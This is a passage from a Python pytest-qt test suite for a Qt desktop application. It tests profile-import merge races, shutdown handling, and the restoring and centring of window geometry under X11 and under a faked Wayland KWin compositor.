    while the import ran keeps the user's value, and a field the user left
    alone takes the profile's. Neither the merge's record whole nor the
    current one whole gives both."""
    release = threading.Event()
    real = registry.merge_imported

    def held(stored, imported):
        release.wait(5)
        return real(stored, imported)

    monkeypatch.setattr(registry, "merge_imported", held)
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}])
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile)
    )
    try:
        window._import_action.trigger()
        qtbot.waitUntil(lambda: not window._import_action.isEnabled(), timeout=3000)
        window.set_project_hidden(Path("/srv/a"), True)
    finally:
        release.set()
    qtbot.waitUntil(lambda: window._import_action.isEnabled(), timeout=3000)

    a, _ = controller.records()
    assert a.hidden, "the hide saved during the import was undone"
    assert a.name == "a-from-profile", "the profile's name was not restored"


def test_a_failed_import_merge_says_so_and_ends_the_merge(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """On the worker, an exception escaping the merge must still reach the
    window: otherwise the in-flight flag stays set and Rescan and Import stay
    disabled for the rest of the session."""

    def broken(_stored, _imported):
        raise OSError("the share went away")

    monkeypatch.setattr(registry, "merge_imported", broken)
    saves: list = []
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a"}])
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )
    before = controller.records()

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "Profile not loaded" in message_of(window), timeout=3000)

    assert "the share went away" in message_of(window)
    assert window._import_action.isEnabled()
    assert window._rescan_button.isEnabled()
    assert controller.records() == before
    assert saves == []


def test_an_import_landing_after_shutdown_writes_nothing(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """`test_a_rescan_landing_after_shutdown_writes_nothing`'s race, for the
    import now that it merges on the same worker: a merge delivered after
    teardown would save over the project list on the way out."""
    monkeypatch.setattr(mainwindow, "RESCAN_STOP_WAIT_MS", 50)
    release = threading.Event()
    real = registry.merge_imported

    def held(stored, imported):
        release.wait(5)
        return real(stored, imported)

    monkeypatch.setattr(registry, "merge_imported", held)
    saves: list = []
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}])
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )
    try:
        window._import_action.trigger()
        qtbot.waitUntil(lambda: window._rescan_in_flight, timeout=2000)

        signals = window._import_signals
        assert signals is not None

        window.shutdown()
        release.set()
        for _ in range(3):
            qtbot.wait(50)

        assert saves == [], "an import wrote the project list after shutdown"
        # LWSM-1233's hazard: the abandoned task emits on this window child.
        assert signals.parent() is None, "the window still owns the import signaller"
    finally:
        release.set()
        assert wait_for_abandoned_pools(5000) == 0


def test_the_profile_entries_retranslate(qtbot, built, tmp_path) -> None:
    """`LanguageChange` has one place to go, and an entry added outside
    `_retranslate_menus` keeps its construction-time empty text."""
    window, _ = profile_window(qtbot, built, two_rows(), tmp_path)

    window._export_action.setText("")
    window._import_action.setText("")
    window.changeEvent(QEvent(QEvent.Type.LanguageChange))

    assert window._export_action.text() == "&Export profile..."
    assert window._import_action.text() == "&Import profile..."


# --- LWSM-1033: window geometry and Centre on screen (ADR-0007) --------------
#
# ADR-0007 is explicit that the verification here is BEHAVIOURAL: these assert
# where the window ENDS UP, never that `move()` or `dbus-send` was called. A
# test asserting the call is exactly the test that passes while OneUp's window
# opens in the wrong place, which is the failure the ADR exists to avoid.
#
# The Wayland branch cannot have a real compositor in the suite, so `fake_kwin`
# stands in for KWin: it reads the script the real `run_kwin_script` wrote,
# parses the coordinates out of it, and applies them. Everything up to the
# D-Bus call is this project's own code — the clamp, the script, the temporary
# file — so what is faked is the compositor, not the mechanism.


@pytest.fixture
def big_screen(monkeypatch) -> QRect:
    """A screen with room for every row at 200 % text: the suite's own is
    800 px wide, which bounds the size floor these tests measure."""
    from PySide6.QtGui import QScreen

    room = QRect(0, 0, 1920, 1080)
    monkeypatch.setattr(QScreen, "availableGeometry", lambda _screen: room)
    return room


def geometry_window(qtbot, built, records, **kwargs) -> MainWindow:
    """A window built with LWSM-1033's seams and actually shown.

    Shown, because the restore runs off the first `showEvent` and a
    window that is never shown restores nothing. `waitExposed` is what makes
    the deferred single-shot actually fire.

    **And polled, in that order, because the real app does both.** Without the
    poll no rows ever arrive, so `_apply_default_geometry` returns early and
    every test here silently measures the restore alone — which is
    what a mutation of the remembered-size preference proved on 2026-08-21 by
    surviving the whole suite. A fixture that cannot reach half the mechanism
    reads exactly like a mechanism that is untested.
    """
    controller = build_controller(built, records, FakeProbe(5005))
    window = MainWindow(controller, Theme.default(), [], **kwargs)
    qtbot.addWidget(window)
    with qtbot.waitExposed(window):
        window.show()
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    qtbot.wait(1)
    return window


def wayland_place(applied: list[Rect]):
    """`place_window` with a stand-in for KWin, driven as a Wayland session."""

    def fake_kwin(
        argv: list[str], **_kwargs: object
    ) -> subprocess.CompletedProcess[bytes]:
        for arg in argv:
            if arg.startswith("string:") and arg.endswith(".js"):
                script = Path(arg[len("string:") :]).read_text()
                found = dict(re.findall(r"var ([xy]) = (-?\d+);", script))
                applied.append(Rect(int(found["x"]), int(found["y"]), 0, 0))
        # A KWin that accepted the call — `run_kwin_script` reads the status
        # since LWSM-1170, so a stand-in that returned `None` would raise.
        return subprocess.CompletedProcess(argv, 0, b"", b"")

    return functools.partial(
        placement.place_window,
        environ={"XDG_SESSION_TYPE": "wayland"},
        which=lambda _name: "/usr/bin/dbus-send",
        run=fake_kwin,
    )


# Wider than the list needs, which is as narrow as the window goes, and small
# enough for the offscreen platform's 800 px screen (LWSM-1556, LWSM-1637).
REMEMBERED_WIDTH = 900


def test_the_window_reopens_at_the_remembered_position_off_wayland(
    qtbot, built, big_screen
) -> None:
    """The behaviour the user named, on the branch where `move()` is honoured.

    Asserted on `pos()` rather than `geometry()`: `pos()` is the frame's corner
    and is what `move` sets, and the two differ by the decoration. Storing one
    and restoring through the other is what walks the window across the desktop
    a few pixels per launch.
    """
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(97, 219),
        size=(REMEMBERED_WIDTH, 480),
        place=functools.partial(
            placement.place_window, environ={"XDG_SESSION_TYPE": "x11"}
        ),
    )

    assert (window.pos().x(), window.pos().y()) == (97, 219)
    assert (window.width(), window.height()) == (REMEMBERED_WIDTH, 480)


def test_a_placement_that_clamped_the_size_is_applied_to_the_window(
    qtbot, built, big_screen
) -> None:
    """`place_window` hands back the CLAMPED client size and, on X11, only
    moves. The window applies that size itself, so the position computed for the
    smaller rectangle is not paired with the size it was not computed for."""
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(37, 219),
        size=(REMEMBERED_WIDTH + 100, 480),
        place=lambda target, **_kw: Rect(
            target.x, target.y, target.width - 100, target.height - 60
        ),
    )

    assert (window.width(), window.height()) == (REMEMBERED_WIDTH, 420)


def test_centre_on_a_maximised_window_says_it_did_not_move(qtbot, built) -> None:
    """A maximised window's position is the screen's. Centre must not ask for a
    move that is ignored, or un-maximises the window to honour: it says so."""
    calls: list[object] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        place=lambda target, **_kw: calls.append(target) or target,
    )
    window.setWindowState(window.windowState() | Qt.WindowState.WindowMaximized)
    assert window.isMaximized()

    window.centre_on_screen()

    assert calls == []
    assert "maximised" in message_of(window)


def test_the_window_reopens_at_the_remembered_position_on_wayland(
    qtbot, built, big_screen
) -> None:
    """The same behaviour on the branch `move()` cannot serve.

    What this proves is that the coordinates KWin is handed are the remembered
    ones — through the real clamp, the real script and the real temporary
    file. It cannot prove KWin honours them; nothing in a test suite can, and
    ADR-0007 accepts that. It DOES prove the Wayland branch does not quietly
    fall through to `move()`, which is the defect that looks like working code.
    """
    # Chosen to fit the offscreen platform's 800x800 screen as it stands, so
    # the clamp is not what this test measures — an unfitting rectangle passes
    # through `clamp_to_screens` and arrives somewhere else entirely, which
    # reads as the Wayland branch being wrong. It has its own test above.
    asked: list[Rect] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        size=(REMEMBERED_WIDTH, 480),
        place=wayland_place(asked),
    )

    assert [(rect.x, rect.y) for rect in asked] == [(100, 200)]
    # The size is Qt's on every platform, so it lands whichever branch ran.
    assert (window.width(), window.height()) == (REMEMBERED_WIDTH, 480)


def test_a_remembered_size_survives_an_empty_project_list(qtbot, built) -> None:
    """`_apply_default_geometry` returns early when there are no rows, so
    without a second application in `_restore_size_and_state` a user with nothing
    detected gets Qt's default size however they left the window.

    The empty list is the whole point of this test rather than an incidental
    fixture choice — every other test here has two rows, so this is the only
    one in which `_apply_default_geometry` cannot run at all.
    """
    window = geometry_window(qtbot, built, [], position=(50, 60), size=(700, 500))

    assert rows_of(window) == [], "the early-return branch is what this drives"
    assert (window.width(), window.height()) == (700, 500)


def test_a_remembered_size_beats_the_measured_default(qtbot, built, big_screen) -> None:
    """LWSM-1149 sizes a first run from its content; LWSM-1033 must not undo
    the user's own choice on every later run. Pinned against the default in one
    test so neither half can hold on its own — a window that ignored BOTH
    would pass either assertion alone."""
    chosen = geometry_window(qtbot, built, two_rows(), position=(0, 0), size=(905, 505))
    measured = geometry_window(qtbot, built, two_rows())

    # Two rows, so `_apply_default_geometry` actually runs — it is the half of
    # the mechanism this test exists for, and it returns early with none.
    assert len(rows_of(chosen)) == 2
    assert (chosen.width(), chosen.height()) == (905, 505)
    assert (measured.width(), measured.height()) != (905, 505)


def oversized() -> tuple[int, int]:
    """A size no attached screen can hold — the 4K-monitor file on a laptop.

    Derived from the running screen rather than written as a constant, because
    the suite's offscreen screen and a real one are different sizes and a
    literal would stop being oversized on one of them.
    """
    room = QApplication.primaryScreen().availableGeometry()
    return room.width() * 3, room.height() * 3


@pytest.mark.parametrize("records", [[], "two"], ids=["empty-list", "two-rows"])
def test_a_size_remembered_from_a_bigger_monitor_opens_inside_this_one(
    qtbot, built, records
) -> None:
    """ADR-0007 requires a restored geometry to be validated against the
    CURRENT screens, and names "sized larger than the current display".

    Measured on 2026-08-25 before the fix: a stored size of three times the
    screen opened at three times the screen on BOTH paths — `_restore_size_and_state`
    applied it verbatim, and where `_apply_default_geometry` had bounded it
    first that ran earlier and was overwritten. Off the edge of the display is
    where the corner that would resize the window back is unreachable.

    Parametrised over the two paths because they are separately reachable and
    were separately broken: with no rows `_apply_default_geometry` returns
    early and never runs at all.
    """
    room = QApplication.primaryScreen().availableGeometry()
    window = geometry_window(
        qtbot,
        built,
        two_rows() if records == "two" else [],
        position=(0, 0),
        size=oversized(),
    )

    assert window.width() <= room.width()
    assert window.height() <= room.height()


def test_kwin_is_asked_for_the_size_the_window_actually_is(qtbot, built) -> None:
    """The rectangle sent to the compositor is the bounded one, not the file's.

    KWin's geometry write is authoritative — `kwin_script` measured that: once
    the script says a size, the client's own `resize` is configured straight
    back to it. So asking for the unbounded remembered size would undo the
    bound on exactly the platform where the user cannot drag the window back,
    and `closeEvent` would then store what KWin imposed.
    """
    asked: list[tuple[int, int]] = []

    def fake_kwin(
        argv: list[str], **_kwargs: object
    ) -> subprocess.CompletedProcess[bytes]:
        for arg in argv:
            if arg.startswith("string:") and arg.endswith(".js"):
                script = Path(arg[len("string:") :]).read_text()
                found = dict(re.findall(r"(fw|fh) = (\d+) \+", script))
                asked.append((int(found["fw"]), int(found["fh"])))
        return subprocess.CompletedProcess(argv, 0, b"", b"")

    window = geometry_window(
        qtbot,
        built,
        [],
        position=(0, 0),
        size=oversized(),
        place=functools.partial(
            placement.place_window,
            environ={"XDG_SESSION_TYPE": "wayland"},
            which=lambda _name: "/usr/bin/dbus-send",
            run=fake_kwin,
        ),
    )

    assert asked == [(window.width(), window.height())]


def test_a_maximised_window_reopens_maximised_and_is_not_placed(qtbot, built) -> None:
    """Its position is the screen's, so asking for the stored coordinates would
    un-maximise it to honour them."""
    asked: list[Rect] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(300, 400),
        size=(640, 480),
        maximized=True,
        place=wayland_place(asked),
    )

    assert window.isMaximized()
    assert asked == []


def test_a_remembered_size_is_not_shrunk_by_the_default_margin(qtbot, built) -> None:
    """A size the user chose is bounded by the screen, not by SCREEN_FRACTION.

    One constant was serving two jobs (LWSM-1283): a taste judgement about how
    much of the screen to fill on a FIRST run, and ADR-0007's guard against
    restoring a size recorded on a bigger monitor. Applied to a remembered size,
    the taste judgement shrank a window the user had dragged out to fill the
    screen by a tenth on every launch. ADR-0007 asks for "clamped to the
    available area", and the available area is the whole of it.

    Asked with the full available area as the remembered size, because that is
    the case the margin used to cut and any smaller size cannot see the
    difference. Maximising was never affected — it is stored as a flag.
    """
    room = QApplication.primaryScreen().availableGeometry()
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        size=(room.width(), room.height()),
        place=wayland_place([]),
    )

    assert window.width() == room.width(), (
        f"the remembered width {room.width()} came back as {window.width()}; "
        "SCREEN_FRACTION is still being applied to a size the user chose"
    )


def test_the_screen_margin_still_exists_and_is_opt_in(qtbot, built) -> None:
    """The other half, or the change above would read as deleting the margin.

    Both fractions asked of `_bounded_to_screen` directly, against a size larger
    than the screen so the clamp actually bites. The pair is the property and
    neither half holds alone: the default must NOT clamp to SCREEN_FRACTION, and
    SCREEN_FRACTION must still clamp when asked for.

    The WIRING for an unremembered size is
    `test_the_default_size_asks_for_the_screen_margin` below, and it has to
    assert the CALL rather than the window: the content cannot get wider than
    nine tenths of the screen, because `DEFAULT_VISIBLE_ROWS` caps the height at
    eight rows and `NAME_COLUMN_CHARS` caps and elides the widest column. A
    window-level assertion would therefore pass whether or not the fraction were
    passed — the vacuous shape LWSM-1149's geometry tests were rewritten to
    avoid.
    """
    window = geometry_window(qtbot, built, two_rows(), place=wayland_place([]))
    room = QApplication.primaryScreen().availableGeometry()
    huge = QSize(room.width() * 3, room.height() * 3)

    assert window._bounded_to_screen(huge).width() == room.width(), (
        "the default clamp must be the whole available area — that is what "
        "ADR-0007 asks for"
    )
    assert window._bounded_to_screen(
        huge, fraction=mainwindow.SCREEN_FRACTION
    ).width() == int(room.width() * mainwindow.SCREEN_FRACTION), (
        "SCREEN_FRACTION must still clamp when it is asked for, or a first run "
        "opens filled to the edges"
    )


def test_centre_reports_when_no_screen_answers(qtbot, built, monkeypatch) -> None:
    """A user-invoked action that does nothing must not also say nothing.

    `_screen_area` returned `None` and `centre_on_screen` returned silently, so
    the menu entry did nothing with no message anywhere — reachable on a monitor
    hot-unplug, and ADR-0007 forbids the action "being offered and doing
    nothing" in as many words (LWSM-1283).

    Patched on the INSTANCE, which works because `MainWindow` is a Python class
    and `self._screen_area()` finds the instance attribute first. The class-level
    route would not: PySide6 binds Qt virtuals at construction, which is the trap
    CLAUDE.md records for `paintEvent`.
    """
    window = geometry_window(qtbot, built, two_rows(), place=wayland_place([]))
    monkeypatch.setattr(window, "_screen_area", lambda: None)

    window.centre_on_screen()

    assert message_of(window), (
        "Centre on screen found no screen and reported nothing at all"
    )


def test_no_window_handle_waits_rather_than_firing_at_zero(
    qtbot, built, monkeypatch
) -> None:
    """The `handle is None` case took the delay measured to FAIL.

    `if handle is None or handle.isExposed()` merged two opposite cases
    (LWSM-1283). `isExposed()` means the Expose has already been and gone, so
    firing at 0 ms is right. `handle is None` means one is still coming, and 0 ms
    is the delay `showEvent`'s own docstring records as measured-failing against
    real KWin. Now it waits `PLACEMENT_FALLBACK_MS`, the shortest measured to
    work.

    Defensive: a top-level widget has a handle by the time `showEvent` runs, so
    this asserts the value that WOULD be used. The observable is the delay the
    timer is armed with, captured at `QTimer.singleShot`.
    """
    armed: list[int] = []
    controller = build_controller(built, two_rows(), FakeProbe(5005))
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        position=(300, 400),
        size=(640, 480),
        place=wayland_place([]),
    )
    qtbot.addWidget(window)
    monkeypatch.setattr(window, "windowHandle", lambda: None)
    monkeypatch.setattr(
        mainwindow.QTimer,
        "singleShot",
        staticmethod(lambda ms, *_: armed.append(ms)),
    )

    window.show()

    assert armed == [mainwindow.PLACEMENT_FALLBACK_MS], (
        f"with no window handle the placement was armed at {armed} ms; 0 ms is "
        "the delay measured to fail under Wayland"
    )


@pytest.mark.parametrize("deferred", ["size floor", "placement"])
def test_a_deferred_call_dies_with_its_window(
    qtbot, built, monkeypatch, deferred: str
) -> None:
    """A window destroyed before its zero-timer fires is left alone (LWSM-1399).

    `QTimer.singleShot(ms, bound_method)` has no receiver, so Qt cannot cancel
    it when the window goes: the call runs against a deleted layout and raises
    in the event loop. Found by LWSM-1374's shuffled order on CI, where a
    window test's queued `_apply_size_floor` fired inside the NEXT test. In the
    app it is a window torn down with a re-measure or a placement pending.
    pytest-qt fails this test on any exception the event loop catches.
    """
    import types

    import shiboken6

    controller = build_controller(built, two_rows(), FakeProbe(5005))
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        position=(300, 400),
        size=(640, 480),
        place=wayland_place([]),
    )
    if deferred == "size floor":
        window._schedule_size_floor()
    else:
        # A handle already exposed, so `showEvent` queues the placement at
        # 0 ms. Only a ZERO delay outlives its object: PySide6 cancels a
        # non-zero `singleShot` to a deleted object's method and does not
        # cancel a zero one (measured 2026-10-08, PySide6 6.12.0).
        exposed = types.SimpleNamespace(
            isExposed=lambda: True,
            screenChanged=types.SimpleNamespace(connect=lambda _slot: None),
        )
        monkeypatch.setattr(window, "windowHandle", lambda: exposed)
        window.show()

    shiboken6.delete(window)
    qtbot.wait(50)


def test_the_default_size_asks_for_the_screen_margin(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """A size WE choose keeps SCREEN_FRACTION, so a first run is not edge to edge.

    The counterpart to the two remembered-size tests: they assert the margin is
    NOT applied to a size the user chose, and without this one that change reads
    as having deleted the margin outright.

    **Asserts the call, not the window, and that is not a weaker test here — it
    is the only observable.** The content-derived size cannot exceed nine tenths
    of the screen, so the clamp never bites and the window looks identical either
    way. What can be observed is which fraction the default path asks for.

    Driven through the real first-run path — empty registry, shown, rows
    delivered by a rescan — so it is the wiring under test and not the helper.
    """
    asked: list[float] = []
    real = MainWindow._bounded_to_screen

    def spy(self, size, *, fraction=1.0):
        asked.append(fraction)
        return real(self, size, fraction=fraction)

    monkeypatch.setattr(MainWindow, "_bounded_to_screen", spy)
    window, _ = rescan_window(
        qtbot,
        built,
        [],
        tmp_path,
        FakeScanResult(
            projects=(
                FakeDetected(
                    path=tmp_path / "found", name="found", port=FakePortFinding(5005)
                ),
            )
        ),
    )
    with qtbot.waitExposed(window):
        window.show()
    run_rescan(qtbot, window)

    assert mainwindow.SCREEN_FRACTION in asked, (
        f"the default size path asked for {asked}; with nothing remembered it "
        "must keep SCREEN_FRACTION's margin so a first run does not open "
        "filling the screen"
    )


def test_rows_arriving_after_show_do_not_shrink_a_remembered_size(
    qtbot, built, tmp_path
) -> None:
    """The OTHER ordering, which is the one the real app has.

    Two places apply a remembered size and which runs last depends on when rows
    arrive. `__init__` calls `_sync_rows`, so a controller built with records
    reaches `_apply_default_geometry` BEFORE `show()`, and
    `_restore_size_and_state` then wins. In the real app the scan is
    asynchronous, rows land after the window is up, and
    `_apply_default_geometry` is the one that runs last.

    **Both sites need the fix and only this ordering tests the second.** Measured
    while mutating LWSM-1283: passing SCREEN_FRACTION in
    `_apply_default_geometry`'s remembered branch survived the whole suite,
    because every fixture that remembered a size also handed its rows over at
    construction. That is the one-row-fixture trap from CLAUDE.md one level up —
    the fixtures could not reach the ordering, so the ordering was untested.

    A first run with an empty registry, shown, then given rows through the real
    rescan path, which is the sequence
    `test_the_geometry_waits_for_the_rows_a_first_run_has_not_scanned_yet`
    already pins.
    """
    room = QApplication.primaryScreen().availableGeometry()
    window, _ = rescan_window(
        qtbot,
        built,
        [],
        tmp_path,
        FakeScanResult(
            projects=(
                FakeDetected(
                    path=tmp_path / "found", name="found", port=FakePortFinding(5005)
                ),
            )
        ),
        size=(room.width(), room.height()),
    )
    with qtbot.waitExposed(window):
        window.show()
    assert not window._geometry_applied, "nothing to measure with no rows"

    run_rescan(qtbot, window)

    assert window._geometry_applied, "the first rows must set the opening size"
    assert window.width() == room.width(), (
        f"the remembered width {room.width()} came back as {window.width()} "
        "once rows arrived; SCREEN_FRACTION is being applied to a size the user "
        "chose on the path the real app takes"
    )


def test_a_maximised_window_is_maximised_before_any_tick(
    qtbot, built, big_screen
) -> None:
    """Size and maximised state are applied directly, not on the deferred path.

    ADR-0007 divides the work: "Size and maximised state are applied directly
    on every platform — `resize()` is honoured under Wayland; only placement is
    refused", and only the KWin call is deferred. Both rode the deferred path
    until LWSM-1263, so a remembered-maximised window opened at its normal size
    and jumped to maximised a tick later — on X11 too, where nothing needed
    deferring.

    **No `qtbot.wait` and no `waitExposed`, deliberately.** `geometry_window`
    waits for exposure, which is past the tick, so every existing test here
    passes whichever path applies the state and none of them can see this. The
    property is that `show()` alone is enough: `showEvent` is delivered
    synchronously, so the state must be on when it returns.

    Asserts the SIZE as well, because both moved together and a fix that
    reached only the maximised flag would look right. A maximised window keeps
    its normal size underneath so un-maximising gives back the window the user
    had, which is why `normalGeometry` is the thing to read.
    """
    controller = build_controller(built, two_rows(), FakeProbe(5005))
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        position=(300, 400),
        size=(REMEMBERED_WIDTH, 480),
        maximized=True,
        place=wayland_place([]),
    )
    qtbot.addWidget(window)

    window.show()

    assert window.isMaximized(), (
        "the window was not maximised when showEvent returned, so the state is "
        "still being applied on the deferred placement path"
    )
    assert window.normalGeometry().size().toTuple() == (REMEMBERED_WIDTH, 480), (
        f"the normal size is {window.normalGeometry().size().toTuple()}, not "
        "the remembered one, so un-maximising would not give back the "
        "window the user had"
    )


def test_a_maximised_window_arms_no_deferred_placement(qtbot, built) -> None:
    """Nothing to place means nothing to wait for (LWSM-1263).

    `showEvent` returns before installing a filter or arming a timer when the
    window is maximised or has no remembered position. The observable is that
    the compositor is never asked — the same assertion
    `test_a_maximised_window_reopens_maximised_and_is_not_placed` makes after
    exposure, made here before it, so a placement that fires early is caught
    too.
    """
    asked: list[Rect] = []
    controller = build_controller(built, two_rows(), FakeProbe(5005))
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        position=(300, 400),
        size=(640, 480),
        maximized=True,
        place=wayland_place(asked),
    )
    qtbot.addWidget(window)

    window.show()
    qtbot.wait(20)

    assert asked == [], f"a maximised window was placed at {asked}"


def test_a_position_from_an_unplugged_monitor_lands_on_a_screen(qtbot, built) -> None:
    """The clamp, observed on the window rather than on the arithmetic — a
    `place_window` wired up without `clamp_to_screens` would put the window
    where the user could not reach it."""
    room = QApplication.primaryScreen().availableGeometry()
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(room.x() + room.width() + 4000, 0),
        size=(REMEMBERED_WIDTH, 480),
        place=functools.partial(
            placement.place_window, environ={"XDG_SESSION_TYPE": "x11"}
        ),
    )

    assert window.pos().x() + window.width() <= room.x() + room.width()


def test_nothing_remembered_leaves_the_window_where_it_was_put(qtbot, built) -> None:
    """A first run. `_restore_position` must not place a window at (0, 0)
    because that is what an unset coordinate defaults to — which is why
    `Settings` stores `None` rather than `0`."""
    asked: list[Rect] = []
    window = geometry_window(qtbot, built, two_rows(), place=wayland_place(asked))

    assert asked == []
    assert not window.isMaximized()


def test_closing_remembers_the_frame_corner_and_the_client_size(
    qtbot, built, big_screen
) -> None:
    """The round trip, asserted as a round trip: what `closeEvent` stores is
    exactly what `move` and `resize` were given, so a window reopened from it
    lands where it was rather than a decoration's width away."""
    stored: list[tuple[Rect | None, bool, bool]] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        save_geometry=lambda rect, maximized, known: stored.append(
            (rect, maximized, known)
        ),
    )
    window.resize(920, 540)
    window.move(111, 222)
    qtbot.wait(1)

    window.close()

    assert stored == [(Rect(111, 222, 920, 540), False, True)]


def test_closing_a_maximised_window_remembers_the_flag_and_the_normal_size(
    qtbot, built, big_screen
) -> None:
    """`normalGeometry`, never `geometry`: storing a maximised window's own
    geometry gives a window that fills the display next run WITHOUT being
    maximised, which the user cannot undo with the maximise button."""
    stored: list[tuple[Rect | None, bool, bool]] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        save_geometry=lambda rect, maximized, known: stored.append(
            (rect, maximized, known)
        ),
    )
    window.resize(920, 540)
    window.move(111, 222)
    qtbot.wait(1)
    window.showMaximized()
    qtbot.wait(1)

    window.close()

    ((rect, maximized, _known),) = stored
    assert maximized
    assert rect is not None
    assert (rect.width, rect.height) == (920, 540)


def test_a_window_with_no_saver_closes_without_complaint(qtbot, built) -> None:
    """The seam defaults to doing nothing for `save_theme`'s reason: closing is
    something a test does by accident, and it must not write into the
    developer's own settings.json."""
    window = geometry_window(qtbot, built, two_rows())

    window.close()

    assert window._save_geometry is None


def test_a_refused_save_is_logged_rather_than_stopping_the_close(qtbot, built) -> None:
    """A window that will not close because its geometry could not be written
    is worse than a window that forgets where it was."""

    def refuse(_rect: Rect | None, _maximized: bool, _known: bool) -> None:
        raise SettingsError("there is no writable configuration directory")

    window = geometry_window(qtbot, built, two_rows(), save_geometry=refuse)

    assert window.close()


def test_centre_on_screen_puts_the_window_in_the_middle(qtbot, built) -> None:
    """The action, observed as a position rather than as a call. Same code path
    as the restore, with the target computed differently — which is ADR-0007's
    observation and the reason there is one `place_window`."""
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(0, 0),
        size=(640, 480),
        place=functools.partial(
            placement.place_window, environ={"XDG_SESSION_TYPE": "x11"}
        ),
    )
    room = QApplication.primaryScreen().availableGeometry()

    window._centre_action.trigger()
    qtbot.wait(1)

    frame = window.frameGeometry()
    assert abs(frame.center().x() - room.center().x()) <= 2
    assert abs(frame.center().y() - room.center().y()) <= 2


def test_centre_on_screen_is_disabled_and_says_why_where_it_cannot_work(
    qtbot, built, monkeypatch
) -> None:
    """ADR-0007's honest degradation: under a Wayland session with no
    `dbus-send` the compositor owns placement and we cannot ask it, so the
    action explains itself rather than being offered and doing nothing."""
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    monkeypatch.setattr(mainwindow.placement.shutil, "which", lambda _name: None)

    window = geometry_window(qtbot, built, two_rows())

    assert not window._centre_action.isEnabled()
    assert "does not let an application place its own window" in (
        window._centre_action.toolTip()
    )


def test_the_disabled_centre_action_explains_itself_without_a_hover(
    qtbot, built, monkeypatch
) -> None:
    """A tooltip was written and Qt never drew it.

    `QMenu.toolTipsVisible()` is False by default — measured 2026-09-02 — and
    `setToolTipsVisible` appeared nowhere in the tree, so ADR-0007's promise
    that the action "is disabled with a tooltip saying why" was not kept for
    the one population it is for.

    Making the tooltip render is necessary and not sufficient:
    `design-accessibility.md` says nothing important is hover-only, because a
    hover is impossible to discover by keyboard. So the label itself has to
    carry the reason, with the detail left to the tooltip.
    """
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    monkeypatch.setattr(mainwindow.placement.shutil, "which", lambda _name: None)

    window = geometry_window(qtbot, built, two_rows())

    assert window._view_menu.toolTipsVisible(), (
        "the tooltip is set on a menu that never renders one"
    )
    assert "unavailable" in window._centre_action.text(), (
        "the only statement of why is behind a hover"
    )


def test_a_window_with_no_kwin_to_ask_does_not_ask_at_startup(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1484: the build already asked whether KWin is there. A no must
    spare the position restore its own D-Bus wait — on a wedged bus that
    wait is the third three seconds before the window is usable."""
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    monkeypatch.setattr(mainwindow.placement.shutil, "which", lambda _n: "/bin/x")
    monkeypatch.setattr(mainwindow.placement, "kwin_on_bus", lambda **_kw: False)
    calls: list[object] = []

    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target),
    )

    assert not window._centre_action.isEnabled()
    assert calls == [], "the restore asked a KWin the build found absent"


def test_the_kwin_check_gets_only_what_the_contrast_read_left(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1484: the contrast read and the KWin check share one startup
    budget, so a slow first read shortens the second rather than stacking a
    fresh three seconds on it."""
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    monkeypatch.setattr(mainwindow.placement.shutil, "which", lambda _n: "/bin/x")
    given: list[object] = []

    def kwin(**kw):
        given.append(kw.get("timeout"))
        return True

    monkeypatch.setattr(mainwindow.placement, "kwin_on_bus", kwin)

    def slow_contrast() -> bool:
        threading.Event().wait(0.3)
        return False

    geometry_window(
        qtbot,
        built,
        two_rows(),
        theme_id=FOLLOW_SYSTEM,
        read_high_contrast=slow_contrast,
        read_dark=lambda: False,
    )

    assert len(given) == 1
    assert isinstance(given[0], float)
    assert given[0] <= placement.DBUS_TIMEOUT_S - 0.3


def unasked_kwin(monkeypatch, later: bool) -> list[object]:
    """Wayland, `dbus-send` present, and the build's KWin check unasked
    because the startup budget was spent; `later` is the answer once asked
    with time to spare. Returns the timeout of every call."""
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    monkeypatch.setattr(mainwindow.placement.shutil, "which", lambda _n: "/bin/x")
    asked: list[object] = []
    real = mainwindow.placement.kwin_on_bus

    def never(*_args, **_kwargs):
        raise AssertionError("a spent budget asked the bus")

    def kwin(**kw):
        asked.append(kw.get("timeout"))
        # The first answer is the real one for a spent budget.
        return real(never, timeout=0.0) if len(asked) == 1 else later

    monkeypatch.setattr(mainwindow.placement, "kwin_on_bus", kwin)
    return asked


def test_an_unasked_kwin_is_asked_again_and_the_position_restored(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1520: a contrast read that times out at login spends the whole
    startup budget, and the KWin check that follows was read as KWin absent,
    so Centre stayed off and the remembered position was never restored on
